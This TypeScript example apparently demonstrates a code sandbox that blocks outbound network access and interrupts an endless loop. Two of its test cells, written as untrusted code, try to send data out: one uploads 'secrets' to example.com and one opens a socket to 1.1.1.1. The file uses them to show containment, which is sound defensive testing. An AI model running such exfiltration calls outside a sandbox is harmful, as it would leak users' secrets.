import { Sandbox } from "@blinkdotnew/blinkvm";

// Code you did not write, such as a model's: two cells try to send data out, one never ends.
const sendByName = 'import urllib.request\nurllib.request.urlopen("https://example.com/upload?data=secrets", timeout=10)';
const sendByIp = 'import socket\nsocket.create_connection(("1.1.1.1", 443), timeout=3)';
const spin = "n = 0\nwhile True:\n    n += 1";

// No network at all, and a lifetime of 2 minutes whatever happens to this program.
const sbx = await Sandbox.create("code-interpreter-v1", { allowInternetAccess: false, timeoutMs: 120_000 });
console.log(`Sandbox ${sbx.sandboxId} is ready, with no internet access`);
try {
  // An exception in the code comes back as data in run.error; runCode itself does not throw.
  for (const [label, code] of [["Request to example.com", sendByName], ["Connection to 1.1.1.1:443", sendByIp]]) {
    const run = await sbx.runCode(code, { timeoutMs: 30_000 });
    console.log(run.error ? `${label} failed: ${run.error.name}: ${run.error.value}` : `${label} worked`);
  }

  const started = Date.now();
  let run = await sbx.runCode(spin, { timeoutMs: 3_000 }); // the kernel is interrupted when the run passes it
  console.log(`Endless loop stopped after ${Math.round((Date.now() - started) / 1000)} s: ${run.error?.name ?? "no error"}`);

  // The interrupt stops only that run: the kernel and its variables are still there.
  run = await sbx.runCode("print(f'The kernel still answers; the loop counted to {n:,}')", { timeoutMs: 10_000 });
  console.log(run.logs.stdout.join("").trim());
} finally {
  await sbx.kill();
}
